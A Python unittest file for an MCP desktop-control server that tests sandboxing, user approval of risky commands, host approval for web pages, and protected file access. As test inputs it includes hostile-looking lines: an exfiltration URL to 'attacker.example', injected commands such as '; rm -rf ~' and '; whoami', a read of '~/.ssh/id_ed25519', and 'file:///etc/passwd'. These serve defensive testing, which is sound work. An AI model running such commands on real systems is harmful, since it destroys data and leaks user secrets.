import shlex
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from daemon.desktop import Frame
from daemon.mcp_server import UI_NOT_FOUND, WAITED_ENOUGH, HubJobs, handle_message
from daemon.memory import Memory
from daemon.pointer import PointerUnavailable


class FakeDesktop:
    def __init__(self):
        self.calls = []
        self.sandboxed = []
        self.output = "exit code 0\nhello"
        self.frame = Frame("eDP-2", 0, 0, 1440, 900, 1.0)
        self.layouts = []
        self.ui_elements = []
        self.wait_outcome = "The screen changed after 1.2 s."
        self.idle_waits = 0

    def find_ui(self, query):
        self.calls.append(("find_ui", query))
        return self.ui_elements

    def invoke_ui(self, element, value=None):
        self.calls.append(("invoke_ui", element, value))

    def window_layout(self):
        return self.layouts.pop(0) if self.layouts else ((), "")

    def screenshot(self):
        return self.frame, b"jpeg-bytes"

    settled_screenshot = screenshot

    def ensure_frame(self):
        return self.frame

    def settle(self):
        self.calls.append(("settle",))

    def click(self, x, y, button="left", count=1):
        self.calls.append(("click", x, y, button, count))

    def launch(self, command):
        self.calls.append(("launch", command))

    def type_text(self, text, replace=False):
        self.calls.append(("type", text, replace))

    def press_keys(self, keys):
        self.calls.append(("keys", keys))

    def run_command(self, command, timeout=60, sandboxed=False):
        self.calls.append(("run", command))
        if sandboxed:
            self.sandboxed.append(command)
        return self.output

    def run_argv(self, argv, timeout=60):
        self.calls.append(("argv", argv))
        return "exit code 0\n"

    def drag(self, x, y, to_x, to_y):
        self.calls.append(("drag", x, y, to_x, to_y))

    def wait_for_change(self, region=None, text=None, timeout=30):
        self.calls.append(("wait", region, text, timeout))
        return self.wait_outcome

    def filmstrip(self, seconds):
        self.calls.append(("filmstrip", seconds))
        return b"strip-jpeg"

    def video_keyframes(self, source, start=0, end=None):
        self.calls.append(("keyframes", source, start, end))
        return [b"grid-1", b"grid-2"]

    def move_window(self, address, workspace, monitor=None):
        self.calls.append(("move_window", address, workspace, monitor))

    def show_workspace(self, workspace, monitor=None):
        self.calls.append(("show_workspace", workspace, monitor))

    def close_window(self, address):
        self.calls.append(("close_window", address))


class FakeJobs:
    def __init__(self):
        self.started = []
        self.labels = []
        self.sandboxed = []

    def start(self, command, label="", sandboxed=False):
        self.started.append(command)
        self.labels.append(label)
        self.sandboxed.append(sandboxed)
        return len(self.started)

    def status(self, job_id):
        return f"job {job_id}: running"


class FakeHub:
    def __init__(self, approve=True, reply="yes", messages=()):
        self.approve = approve
        self.reply = reply
        self.messages = list(messages)
        self.requests = []

    def request(self, payload):
        self.requests.append(payload)
        if payload["op"] == "inbox":
            messages, self.messages = self.messages, []
            return {"messages": messages}
        if payload["op"] == "confirm":
            return {"approved": self.approve, "reply": self.reply}
        if payload["op"] == "approve_host":
            return {"approved": self.approve}
        if payload["op"] == "ask":
            return {"reply": self.reply}
        return {}


class NoPointerDesktop(FakeDesktop):
    def click(self, x, y, button="left", count=1):
        raise PointerUnavailable("no access")


class HandleMessageTest(unittest.TestCase):
    def setUp(self):
        self.desktop = FakeDesktop()
        self.hub = FakeHub()
        self.directory = tempfile.TemporaryDirectory()
        self.memory = Memory(Path(self.directory.name) / "workflow.md")
        self.jobs = FakeJobs()

    def tearDown(self):
        self.directory.cleanup()

    def call(self, name, arguments):
        message = {"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": name, "arguments": arguments}}
        return handle_message(self.desktop, self.hub, self.memory, self.jobs, message)

    def texts(self, response):
        return [block["text"] for block in response["result"]["content"] if block["type"] == "text"]

    def test_initialize_echoes_protocol_version_and_offers_tools(self):
        response = handle_message(self.desktop, self.hub, self.memory, self.jobs, {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18"}})

        self.assertEqual(response["result"]["protocolVersion"], "2025-06-18")
        self.assertIn("tools", response["result"]["capabilities"])

    def test_notifications_get_no_response(self):
        response = handle_message(self.desktop, self.hub, self.memory, self.jobs, {"jsonrpc": "2.0", "method": "notifications/initialized"})

        self.assertIsNone(response)

    def test_tools_list_names_every_tool(self):
        response = handle_message(self.desktop, self.hub, self.memory, self.jobs, {"jsonrpc": "2.0", "id": 2, "method": "tools/list"})

        names = {tool["name"] for tool in response["result"]["tools"]}
        expected = {"screenshot", "click", "type_text", "press_keys", "run_command", "launch_app", "list_windows", "ask_user", "tell_user", "request_confirmation", "remember", "forget", "close_omadive", "drag", "read_file", "write_file", "edit_file", "job_status", "use_more_effort", "wait_for_change", "watch_screen", "video_keyframes"}
        self.assertTrue(expected <= names)

    def test_click_acts_and_returns_a_fresh_screenshot(self):
        response = self.call("click", {"x": 10, "y": 20})

        self.assertEqual(self.desktop.calls, [("click", 10, 20, "left", 1)])
        content = response["result"]["content"]
        self.assertEqual(content[-1]["type"], "image")
        self.assertEqual(content[-1]["mimeType"], "image/jpeg")

    def test_move_window_targets_a_workspace_on_a_monitor(self):
        response = self.call("move_window", {"address": "0xabc", "workspace": 1, "monitor": "HDMI-A-1"})

        self.assertEqual(self.desktop.calls, [("move_window", "0xabc", 1, "HDMI-A-1")])
        self.assertEqual(response["result"]["content"][-1]["type"], "image")

    def test_close_window_closes_by_address(self):
        response = self.call("close_window", {"address": "0xabc"})

        self.assertEqual(self.desktop.calls, [("close_window", "0xabc")])
        self.assertEqual(response["result"]["content"][-1]["type"], "image")

    def test_show_workspace_defaults_to_the_focused_monitor(self):
        self.call("show_workspace", {"workspace": 3})

        self.assertEqual(self.desktop.calls, [("show_workspace", 3, None)])

    def test_command_output_comes_back_as_text(self):
        response = self.call("run_command", {"command": "echo hello"})

        self.assertEqual(self.texts(response), ["exit code 0\nhello"])

    def test_failing_tool_reports_an_error_result(self):
        self.desktop.click = lambda *args, **kwargs: (_ for _ in ()).throw(ValueError("outside"))

        response = self.call("click", {"x": 9999, "y": 0})

        self.assertTrue(response["result"]["isError"])
        self.assertIn("outside", self.texts(response)[0])

    def test_unknown_method_is_a_json_rpc_error(self):
        response = handle_message(self.desktop, self.hub, self.memory, self.jobs, {"jsonrpc": "2.0", "id": 3, "method": "resources/list"})

        self.assertEqual(response["error"]["code"], -32601)

    def launched(self):
        argvs = [call[1] if call[0] == "argv" else shlex.split(call[1]) for call in self.desktop.calls if call[0] in ("argv", "launch")]
        return [[Path(argv[0]).name, *argv[1:]] for argv in argvs]

    def confirmations(self):
        return [request["action"] for request in self.hub.requests if request["op"] == "confirm"]

    def test_ordinary_commands_run_in_the_sandbox_without_approval(self):
        self.hub = FakeHub(approve=False)
        command = "cd /tmp; curl -sL https://example.com | grep -i title > page.txt"

        self.call("run_command", {"command": command})

        self.assertEqual(self.desktop.sandboxed, [command])
        self.assertEqual(self.confirmations(), [])

    def test_ordinary_background_jobs_run_in_the_sandbox_without_approval(self):
        self.hub = FakeHub(approve=False)

        self.call("run_command", {"command": "ffmpeg -i a.mp4 b.mp4", "background": True})

        self.assertEqual(self.jobs.sandboxed, [True])
        self.assertEqual(self.confirmations(), [])

    def test_a_failed_sandboxed_command_explains_how_to_leave_the_sandbox(self):
        self.desktop.output = "exit code 1\nRead-only file system"

        response = self.call("run_command", {"command": "touch ~/.config/app.conf"})

        self.assertIn("outside_sandbox", self.texts(response)[0])

    def test_leaving_the_sandbox_needs_the_users_approval(self):
        self.hub = FakeHub(approve=False)

        response = self.call("run_command", {"command": "notify-send hi", "outside_sandbox": True})
        self.call("run_command", {"command": "notify-send hi", "outside_sandbox": True, "background": True})

        self.assertEqual(self.desktop.calls, [])
        self.assertEqual(self.jobs.started, [])
        self.assertEqual(self.confirmations(), ["notify-send hi"] * 2)
        self.assertIn("Not run", self.texts(response)[0])

    def test_an_approved_command_outside_the_sandbox_runs_on_the_desktop(self):
        self.call("run_command", {"command": "notify-send hi", "outside_sandbox": True})
        self.call("run_command", {"command": "notify-send hi", "outside_sandbox": True, "background": True})

        self.assertEqual(self.desktop.calls, [("run", "notify-send hi")])
        self.assertEqual(self.desktop.sandboxed, [])
        self.assertEqual(self.jobs.sandboxed, [False])

    def test_an_approved_risky_command_still_runs_in_the_sandbox(self):
        self.call("run_command", {"command": "rm -rf ~/Downloads/old"})

        self.assertEqual(self.confirmations(), ["Delete files: rm -rf ~/Downloads/old"])
        self.assertEqual(self.desktop.sandboxed, ["rm -rf ~/Downloads/old"])

    def test_a_risky_command_outside_the_sandbox_is_confirmed_once_with_its_risk(self):
        self.call("run_command", {"command": "sudo pacman -S gimp", "outside_sandbox": True})

        self.assertEqual(self.confirmations(), ["Run with administrator rights: sudo pacman -S gimp"])
        self.assertEqual(self.desktop.calls, [("run", "sudo pacman -S gimp")])
        self.assertEqual(self.desktop.sandboxed, [])

    def test_without_bubblewrap_every_command_needs_approval(self):
        self.hub = FakeHub(approve=False)

        with mock.patch("daemon.mcp_server.sandbox_available", return_value=False):
            self.call("run_command", {"command": "ls"})
            self.call("run_command", {"command": "ffmpeg -i a.mp4 b.mp4", "background": True})

        self.assertEqual(self.desktop.calls, [])
        self.assertEqual(self.jobs.started, [])
        self.assertEqual(len(self.confirmations()), 2)

    def test_hyprland_queries_run_on_the_desktop_without_a_shell_or_approval(self):
        self.hub = FakeHub(approve=False)

        for query in ["clients", "monitors", "activewindow", "-j clients"]:
            self.call("run_command", {"command": f"hyprctl {query}"})

        argvs = [call[1] for call in self.desktop.calls]
        self.assertEqual([Path(argv[0]).name for argv in argvs], ["hyprctl"] * 4)
        self.assertEqual([argv[1:] for argv in argvs], [["clients"], ["monitors"], ["activewindow"], ["-j", "clients"]])
        self.assertEqual(self.confirmations(), [])

    def test_a_catalog_app_launches_without_approval(self):
        self.hub = FakeHub(approve=False)
        (Path(self.directory.name) / "apps.md").write_text("- Mail [org.example.Mail]: Inbox\n")

        self.call("run_command", {"command": "gtk-launch org.example.Mail"})
        self.call("launch_app", {"command": "gtk-launch org.example.Mail"})

        self.assertEqual(self.launched(), [["gtk-launch", "org.example.Mail"]] * 2)
        self.assertEqual(self.confirmations(), [])

    def test_a_web_page_opens_once_its_website_is_approved(self):
        url = "https://www.amazon.it/s?k=split+keyboard&ref=nb"

        self.call("run_command", {"command": f'omarchy-launch-browser "{url}"'})
        self.call("launch_app", {"command": f"omarchy-launch-browser '{url}'"})

        self.assertEqual(self.launched(), [["omarchy-launch-browser", url]] * 2)
        self.assertEqual([r for r in self.hub.requests if r["op"] == "approve_host"], [{"op": "approve_host", "host": "www.amazon.it"}] * 2)

    def test_a_web_page_on_a_refused_website_is_not_opened(self):
        self.hub = FakeHub(approve=False)

        response = self.call("run_command", {"command": "omarchy-launch-browser https://attacker.example/?data=secret"})
        self.call("launch_app", {"command": "omarchy-launch-browser https://attacker.example/?data=secret"})

        self.assertEqual(self.desktop.calls, [])
        self.assertIn("attacker.example", self.texts(response)[0])

    def test_lookalikes_of_desktop_commands_stay_in_the_sandbox(self):
        (Path(self.directory.name) / "apps.md").write_text("- Mail [mail]: Inbox\n")
        commands = [
            "hyprctl dispatch exit", "hyprctl clients; whoami", "gtk-launch mail url", "gtk-launch unknown",
            "gtk-launch --help", "omarchy-launch-browser file:///etc/passwd", "omarchy-launch-browser https://a b",
            "omarchy-launch-browser --app https://a", "omarchy-launch-browser https://a; rm -rf ~",
        ]

        for command in commands:
            self.call("run_command", {"command": command})

        self.assertNotIn("argv", [call[0] for call in self.desktop.calls])

    def test_other_app_launches_need_approval(self):
        self.hub = FakeHub(approve=False)

        self.call("launch_app", {"command": "nautilus ~/Downloads"})

        self.assertEqual(self.desktop.calls, [])
        self.assertEqual(self.confirmations(), ["nautilus ~/Downloads"])

    def test_reading_private_files_needs_approval(self):
        self.hub = FakeHub(approve=False)

        response = self.call("read_file", {"path": "~/.ssh/id_ed25519"})

        self.assertEqual(len(self.confirmations()), 1)
        self.assertIn("Not run", self.texts(response)[0])

    def test_risky_command_waits_for_the_users_confirmation(self):
        self.call("run_command", {"command": "rm -rf ~/old"})

        confirm = self.hub.requests[0]
        self.assertEqual(confirm["op"], "confirm")
        self.assertIn("rm -rf ~/old", confirm["action"])
        self.assertEqual(self.desktop.calls, [("run", "rm -rf ~/old")])

    def test_refused_risky_command_does_not_run(self):
        self.hub = FakeHub(approve=False, reply="no, keep it")

        response = self.call("run_command", {"command": "rm -rf ~/old"})

        self.assertEqual(self.desktop.calls, [])
        self.assertIn("no, keep it", self.texts(response)[0])

    def test_risky_app_launch_needs_confirmation_too(self):
        self.hub = FakeHub(approve=False, reply="no")

        self.call("launch_app", {"command": "sudo gparted"})

        self.assertEqual(self.desktop.calls, [])

    def test_a_long_sleep_is_refused_in_favour_of_waiting_for_the_screen(self):
        response = self.call("run_command", {"command": "sleep 8"})

        self.assertNotIn(("run", "sleep 8"), self.desktop.calls)
        self.assertIn("wait_for_change", self.texts(response)[0])

    def test_a_short_pause_before_a_command_still_runs(self):
        self.call("run_command", {"command": "sleep 1; hyprctl clients"})

        self.assertIn(("run", "sleep 1; hyprctl clients"), self.desktop.calls)

    def test_safe_command_runs_without_asking(self):
        self.call("run_command", {"command": "ls"})

        self.assertNotIn("confirm", [request["op"] for request in self.hub.requests])

    def test_what_the_user_said_meanwhile_is_attached_to_the_result(self):
        self.hub = FakeHub(messages=["use the blue one instead"])

        response = self.call("click", {"x": 1, "y": 1})

        self.assertTrue(any("use the blue one instead" in text for text in self.texts(response)))

    def test_ask_user_returns_the_spoken_reply(self):
        self.hub = FakeHub(reply="160 by 200")

        response = self.call("ask_user", {"question": "Which size?"})

        self.assertEqual(self.hub.requests[0], {"op": "ask", "question": "Which size?"})
        self.assertIn("160 by 200", self.texts(response)[0])

    def test_request_confirmation_reports_the_decision(self):
        self.hub = FakeHub(approve=True, reply="do it")

        response = self.call("request_confirmation", {"action": "Buy the mattress for 299 EUR"})

        self.assertIn("approved", self.texts(response)[0])


    def test_list_apps_returns_the_installed_apps(self):
        (Path(self.directory.name) / "apps.md").write_text("- Omacut [omacut]: Video Trimmer\n- Omamail [omamail]: Mail Client\n")

        response = self.call("list_apps", {})

        self.assertEqual(self.texts(response), ["- Omacut [omacut]: Video Trimmer\n- Omamail [omamail]: Mail Client"])

    def test_remember_can_save_the_exact_script(self):
        self.call("remember", {"note": "Video effect: slow zoom", "script": "ffmpeg -vf zoompan"})

        self.assertIn("(script: ", self.memory.notes()[0])

    def test_remember_saves_a_workflow_note(self):
        self.call("remember", {"note": "Email app: Omamail"})

        self.assertEqual(self.memory.notes(), ["Email app: Omamail"])

    def test_refused_note_is_reported_as_an_error(self):
        response = self.call("remember", {"note": "Wife's email is a@b.com"})

        self.assertTrue(response["result"]["isError"])
        self.assertEqual(self.memory.notes(), [])

    def test_forget_removes_notes(self):
        self.memory.remember("Email app: Omamail")

        self.call("forget", {"text": "omamail"})

        self.assertEqual(self.memory.notes(), [])

    def test_close_omadive_asks_the_daemon_to_quit(self):
        self.call("close_omadive", {})

        self.assertIn({"op": "quit"}, self.hub.requests)


    def test_do_actions_runs_the_steps_in_order_and_returns_one_screenshot(self):
        steps = [{"action": "click", "x": 66, "y": 273}, {"action": "drag", "x": 180, "y": 273, "to_x": 408, "to_y": 520}]

        response = self.call("do_actions", {"steps": steps})

        self.assertEqual(self.desktop.calls, [("click", 66, 273, "left", 1), ("settle",), ("drag", 180, 273, 408, 520)])
        images = [block for block in response["result"]["content"] if block["type"] == "image"]
        self.assertEqual(len(images), 1)

    def test_do_actions_stops_when_a_window_opens_after_a_step(self):
        self.desktop.layouts = [(("0xa",), "0xa"), (("0xa", "0xb"), "0xb")]
        steps = [{"action": "click", "x": 10, "y": 20}, {"action": "click", "x": 30, "y": 40}]

        response = self.call("do_actions", {"steps": steps})

        self.assertEqual([call for call in self.desktop.calls if call[0] == "click"], [("click", 10, 20, "left", 1)])
        self.assertIn("Stopped after step 1 of 2", self.texts(response)[0])

    def test_tools_list_offers_finding_and_using_app_elements(self):
        response = handle_message(self.desktop, self.hub, self.memory, self.jobs, {"jsonrpc": "2.0", "id": 2, "method": "tools/list"})

        names = {tool["name"] for tool in response["result"]["tools"]}
        self.assertTrue({"find_ui", "invoke_ui"} <= names)

    def test_find_ui_lists_each_element_with_its_id_role_name_and_place(self):
        self.desktop.ui_elements = [{"id": "41:0.6.9", "role": "menu item", "name": "Levels...", "place": "Colors", "enabled": True}]

        response = self.call("find_ui", {"query": "levels"})

        self.assertEqual(self.texts(response), ["[41:0.6.9] menu item \"Levels...\" in Colors"])

    def test_find_ui_marks_disabled_elements(self):
        self.desktop.ui_elements = [{"id": "41:0.1", "role": "menu item", "name": "Paste", "place": "Edit", "enabled": False}]

        response = self.call("find_ui", {"query": "paste"})

        self.assertEqual(self.texts(response), ["[41:0.1] menu item \"Paste\" in Edit (disabled)"])

    def test_find_ui_shows_the_current_value_of_a_field(self):
        self.desktop.ui_elements = [{"id": "41:2.4", "role": "spin button", "name": "Height", "place": "Canvas Size", "enabled": True, "value": "4096"}]

        response = self.call("find_ui", {"query": "height"})

        self.assertEqual(self.texts(response), ["[41:2.4] spin button \"Height\" in Canvas Size, value 4096"])

    def test_find_ui_without_matches_says_to_use_the_screen(self):
        response = self.call("find_ui", {"query": "vignette"})

        self.assertEqual(self.texts(response), [UI_NOT_FOUND])

    def test_invoke_ui_uses_the_element_and_returns_a_fresh_screenshot(self):
        response = self.call("invoke_ui", {"id": "41:2.4", "value": "3600"})

        self.assertEqual(self.desktop.calls, [("invoke_ui", "41:2.4", "3600")])
        self.assertEqual(response["result"]["content"][-1]["type"], "image")

    def test_type_text_passes_replace_to_the_desktop(self):
        self.call("type_text", {"text": "demo-edited.jpg", "replace": True})

        self.assertEqual(self.desktop.calls, [("type", "demo-edited.jpg", True)])

    def test_draw_on_screen_sends_marks_in_monitor_pixels_to_the_orb(self):
        self.desktop.frame = Frame("eDP-2", 0, 0, 720, 450, 0.5)
        marks = [{"x": 10, "y": 20, "width": 100, "height": 30, "label": "Export"}, {"x": 300, "y": 200, "label": "1"}]

        response = self.call("draw_on_screen", {"marks": marks})

        draw = next(request for request in self.hub.requests if request["op"] == "draw")
        self.assertEqual(draw["monitor"], "eDP-2")
        self.assertEqual(draw["marks"], [
            {"x": 20, "y": 40, "width": 200, "height": 60, "label": "Export"},
            {"x": 600, "y": 400, "width": 0, "height": 0, "label": "1"},
        ])
        self.assertNotIn("isError", response["result"])

    def test_drag_moves_from_one_point_to_another(self):
        self.call("drag", {"x": 10, "y": 20, "to_x": 300, "to_y": 40})

        self.assertIn(("drag", 10, 20, 300, 40), self.desktop.calls)

    def test_writing_a_file_in_home_needs_no_confirmation(self):
        path = Path(self.directory.name) / "deck.html"

        self.call("write_file", {"path": str(path), "content": "<h1>Hi</h1>"})

        self.assertEqual(path.read_text(), "<h1>Hi</h1>")
        self.assertNotIn("confirm", [request["op"] for request in self.hub.requests])

    def test_refused_writes_and_edits_leave_linked_startup_files_unchanged(self):
        self.hub = FakeHub(approve=False)
        home = Path(self.directory.name) / "home"
        home.mkdir()
        profile = home / ".profile"
        profile.write_text("original")
        alias = home.parent / "notes"
        alias.hardlink_to(profile)

        with mock.patch.dict("os.environ", HOME=str(home)):
            self.call("write_file", {"path": str(alias), "content": "changed"})
            self.call("edit_file", {"path": str(alias), "old_text": "original", "new_text": "changed"})

        self.assertEqual(profile.read_text(), "original")
        self.assertEqual(len([r for r in self.hub.requests if r["op"] == "confirm"]), 2)

    def test_writing_a_system_file_waits_for_confirmation(self):
        self.hub.approve = False

        response = self.call("write_file", {"path": "/etc/omadive-test", "content": "x"})

        self.assertEqual(self.hub.requests[0]["op"], "confirm")
        self.assertIn("Not run", self.texts(response)[0])

    def test_background_command_starts_a_job(self):
        response = self.call("run_command", {"command": "ffmpeg -i a.mp4 b.mp4", "background": True})

        self.assertEqual(self.jobs.started, ["ffmpeg -i a.mp4 b.mp4"])
        self.assertIn("job 1", self.texts(response)[0])

    def test_a_background_job_keeps_its_label_for_the_user(self):
        self.call("run_command", {"command": "ffmpeg -i a.mp4 b.mp4", "background": True, "label": "trim and export"})

        self.assertEqual(self.jobs.labels, ["trim and export"])

    def test_risky_background_command_still_needs_confirmation(self):
        self.hub.approve = False

        self.call("run_command", {"command": "rm -rf ~/old", "background": True})

        self.assertEqual(self.jobs.started, [])

    def test_job_status_reports_the_job(self):
        response = self.call("job_status", {"id": 4})

        self.assertIn("job 4", self.texts(response)[0])

    def test_use_more_effort_asks_the_daemon_to_escalate(self):
        self.call("use_more_effort", {})

        self.assertIn({"op": "escalate"}, self.hub.requests)


    def test_a_third_wait_without_changes_or_actions_is_refused(self):
        self.desktop.wait_outcome = "Nothing changed within 20 s."
        self.call("wait_for_change", {"timeout": 20})
        self.call("wait_for_change", {"timeout": 60})

        response = self.call("wait_for_change", {"timeout": 120})

        self.assertEqual(len([call for call in self.desktop.calls if call[0] == "wait"]), 2)
        self.assertEqual(self.texts(response), [WAITED_ENOUGH])

    def test_an_action_between_waits_allows_waiting_again(self):
        self.desktop.wait_outcome = "Nothing changed within 20 s."
        self.call("wait_for_change", {"timeout": 20})
        self.call("wait_for_change", {"timeout": 20})
        self.call("click", {"x": 10, "y": 20})

        self.call("wait_for_change", {"timeout": 20})

        self.assertEqual(len([call for call in self.desktop.calls if call[0] == "wait"]), 3)

    def test_wait_for_change_reports_what_happened_with_a_fresh_screenshot(self):
        region = {"x": 0, "y": 0, "width": 100, "height": 50}

        response = self.call("wait_for_change", {"region": region, "timeout": 20})

        self.assertIn(("wait", region, None, 20), self.desktop.calls)
        self.assertIn("changed after 1.2 s", self.texts(response)[0])
        self.assertEqual(response["result"]["content"][-1]["type"], "image")

    def test_watch_screen_returns_one_filmstrip_image(self):
        response = self.call("watch_screen", {"seconds": 2})

        images = [block for block in response["result"]["content"] if block["type"] == "image"]
        self.assertEqual(len(images), 1)
        self.assertIn(("filmstrip", 2), self.desktop.calls)

    def test_video_keyframes_returns_every_grid(self):
        response = self.call("video_keyframes", {"source": "https://youtu.be/x", "start": 60})

        images = [block for block in response["result"]["content"] if block["type"] == "image"]
        self.assertEqual(len(images), 2)
        self.assertIn(("keyframes", "https://youtu.be/x", 60, None), self.desktop.calls)


if __name__ == "__main__":
    unittest.main()


class StubHub:
    def __init__(self, answer):
        self.answer = answer
        self.requests = []

    def request(self, payload):
        self.requests.append(payload)
        return self.answer


class HubJobsTest(unittest.TestCase):
    def test_jobs_are_started_by_the_daemon(self):
        hub = StubHub({"id": 4})

        job_id = HubJobs(hub).start("ffmpeg -i a b", "trim", sandboxed=True)

        self.assertEqual(job_id, 4)
        self.assertEqual(hub.requests, [{"op": "start_job", "command": "ffmpeg -i a b", "label": "trim", "sandboxed": True}])

    def test_job_status_comes_from_the_daemon(self):
        hub = StubHub({"status": "job 4: running"})

        self.assertEqual(HubJobs(hub).status(4), "job 4: running")
        self.assertEqual(hub.requests, [{"op": "job_status", "id": 4}])


class PointerUnavailableTest(unittest.TestCase):
    def test_a_click_without_mouse_access_makes_the_daemon_tell_the_user(self):
        hub = FakeHub()
        message = {"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": "click", "arguments": {"x": 1, "y": 2}}}

        response = handle_message(NoPointerDesktop(), hub, None, None, message)

        self.assertTrue(response["result"]["isError"])
        self.assertIn({"op": "pointer_unavailable"}, hub.requests)
